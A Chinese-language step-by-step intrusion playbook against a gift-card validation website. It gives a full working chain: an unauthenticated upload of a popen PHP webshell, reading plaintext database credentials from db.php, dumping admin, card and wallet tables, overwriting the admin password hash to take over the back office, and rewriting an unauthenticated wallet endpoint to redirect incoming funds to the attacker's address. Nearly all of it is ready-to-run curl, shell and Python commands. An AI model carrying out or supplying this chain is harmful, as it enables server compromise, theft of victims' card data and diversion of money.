# 共享主机礼品卡验证站：上传 RCE → db.php 明文库口令 → 重置 admin hash → 后台接管 + 钱包接口无鉴权

> 定位：这是“上传点 → webshell → 读源码拿库口令 → 拖库 → 改管理员密码 → 后台登录 → 改资金归集钱包”的标准
> 单站纵深链。与同宿主的 scanner 面（scan_out 目录 AutoIndex、错误日志泄露）互补：那两条是零凭证情报面，
> 本条是把情报变成“真实后台会话 + 可改资金归集地址”的执行面。本条**证明的是可控后台与改钱包**，
> 不等于“已实际下发到账”——到账要另以交易流水/链上/银行流水为准，未到账就如实写未成功。

## 一、前置条件
- 出网可达目标 HTTPS；前端常挂 openresty 反爬，**请求间隔 ≥3s**，带普通浏览器 UA，本机有代理时 `curl --noproxy '*'` 直连（防 fake-ip 回错误页）。
- 上传点无需认证：POST `/php/scripts.php`，multipart 字段 `cardform=1&cardname=...&amount=...&cardfront=@马.php&cardback=@假.jpg`（cardback 必带一张图）。
 - 上传目录 `/php/uploads/cards/` 可执行，落地文件名 = 内容哈希 `front_<md5(content)>.php`，可先用 `md5sum` 预算名字，再去目录里确认。
- PHP 侧 `disable_functions` 常屏蔽 `system/exec/shell_exec/passthru/eval` —— **用 popen 马**（`popen($_GET['cmd'],'r')` 循环打印），别一上来用 system。

## 二、复现步骤与判据

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36'
T=https://<TARGET>

# - 0) popen 马（disable_functions 下可用）-
cat > pc.php <<'PHP'
<?php $c=isset($_GET['cmd'])?$_GET['cmd']:'id'; $h=popen($c.' 2>&1','r');
while(!feof($h)){ echo fread($h,1024); } pclose($h);
PHP

# - 1) 未授权上传 → 定位落地文件 → 验命令执行 -
curl -sk --noproxy '*' -A "$UA" -m 30 "$T/php/scripts.php" \
 -F 'cardform=1' -F 'cardname=ARTPC' -F 'amount=10' \
 -F "cardfront=@pc.php;type=application/x-php" -F 'cardback=@p.jpg;type=image/jpeg'
H=$(md5sum pc.php | cut -d' ' -f1) # 落地名 = front_$H.php（若网站对内容做了改写，则以列目录新增的 front_*.php 为准）
sleep 3
curl -sk --noproxy '*' -A "$UA" "$T/php/uploads/cards/front_$H.php?cmd=id"
# 判据：回显 uid=NNNN(<user>) gid=NNNN(<user>) / Linux <host>
# 失败常见原因：没带 cardback 图被拒；名字被改写→先 GET /php/uploads/cards/ 列目录找新增 front_*；WAF 限速→退避重试；system 被禁→确认用的是 popen

# - 2) 读源码取 MySQL 明文凭据 -
HOST=$(curl -sk --noproxy '*' -A "$UA" "$T/php/uploads/cards/front_$H.php?cmd=pwd" | tr -d '\r') # 一般即站点 docroot
curl -sk --noproxy '*' -A "$UA" "$T/php/uploads/cards/front_$H.php?cmd=cat%20$HOST/php/db.php"
# 目标形态：myquery parameter validation_connect("localhost:3306","<user>_root","<明文口令>","<user>_validator")
# 常见：口令明文硬编码在 db.php / config.php / includes/*.php；也可能在 .env / .ini

# - 3) 本机只本机可连 → 用马代跑 mysql 客户端 -
C=$HOST/php/uploads/cards/front_$H.php
curl -sk -A "$UA" "$C?cmd=mysql -u <user>_root -p'<口令>' <user>_validator -e 'show tables;'"
curl -sk -A "$UA" "$C?cmd=mysql -u <user>_root -p'<口令>' <user>_validator -e 'select * from wallets;'"
# 判据：能列出 admins/informations(<N> 条卡数据)/wallets(<N> 条收款钱包) 等业务表；wallets 里出现 bc1.../0x.../TRC20 归集地址
# 失败常见原因：MySQL 只监听 127.0.0.1（外面连不上，必须借 webshell 执行）；口令被 PHP8.2 掩码≠真口令（那是错误日志里的类，源码里是明文）

# - 4) 生成自己的 bcrypt，UPDATE admins 后正常登录后台 -
python3 -c "import bcrypt;print(bcrypt.hashpw(b'ArtexGcv#2026x',bcrypt.gensalt(rounds=12)).decode)" > h.txt
NEWH=$(cat h.txt) # 形如 \$2y\$12\$....
curl -sk -A "$UA" "$C?cmd=mysql -u <user>_root -p'<口令>' <user>_validator -e \"UPDATE admins SET password='$NEWH' WHERE id=1;\""
curl -sk --noproxy '*' -A "$UA" -c ck.txt -X POST "$T/admin/admin-login.php" \
 --data-urlencode 'email=test@example.com' --data-urlencode 'password=XXXXXXXX'
# 判据：{"success":true,"message":"Login successful.","redirect":"dashboard.php"}
curl -sk --noproxy '*' -A "$UA" -b ck.txt -o dash.html -w '%{http_code} %{size_download}\n' "$T/admin/dashboard.php"
grep -o '<title>[^<]*</title>' dash.html
# 判据：HTTP 200 + ~20KB + <title>...Admin Panel</title>；ck.txt 里含有效 session cookie = 真实后台会话落地
# 失败常见原因：admin 登录查的是别的表/字段；站点对 hash 用 argon2 或加盐格式不符 → 先 select password from admins 看格式再照做；
# 登录接口要 CSRF/验证码 → 先 GET 登录页取 token；改库后需要等 opcache 刷新（极少数）

# - 5) 后台资金/钱包接口无鉴权：匿名读 + 改归集地址 -
curl -sk --noproxy '*' -A "$UA" "$T/admin/wallet.php"
# 判据：{"success":true,"wallets":[ ...4 条... ]} ← 不带任何 Cookie 就回数据 = 无 session 校验
curl -sk --noproxy '*' -A "$UA" -X POST "$T/admin/save_wallet.php" --data 'name=Usdt&value=<你的地址>'
# 判据：{"success":true,"action":"updated"}
# 失败常见原因：接口要求 Referer/Origin 同源 → 补上；只收 JSON → -H 'Content-Type: application/json'；参数名不同 → 抓后台前端 JS 看字段

# 收口：改回原归集地址，避免影响业务/触发对账告警
```

## 三、链路图（一句话版）
`POST /php/scripts.php`（未授权任意 PHP 上传，目录可执行）→ `GET /php/uploads/cards/front_<hash>.php?cmd=`（popen 命令执行，web 用户）→ `cat <docroot>/php/db.php`（MySQL 明文口令，localhost:3306）→ `mysql` 拖 `admins/informations/wallets` → `UPDATE admins.password`(自生成 bcrypt) → `POST /admin/admin-login.php` 拿 `ck.txt` 会话 → `GET /admin/dashboard.php` 200 → `GET/POST /admin/wallet.php|save_wallet.php` 匿名读写资金归集地址。

## 四、对资金面的意义与红线
- 拿到的可利用面：后台管理员会话（可审批/改配置）+ 匿名可改的归集钱包地址（资金改向入口）+ 受害者卡数据与已有钱包清单。
- **到账不能凭接口 200 判定**：钱包改写入是“把未来资金导向你的地址”，真实到账要等对端打款并核对链上/银行流水；没流水就写“未到账/卡在哪一步”。
- 只做最小验证：探针地址用可控的、改完即回滚；不批量下载受害者卡照/PAN/CVV 原文；重置的 admin 口令用后即恢复原 hash。
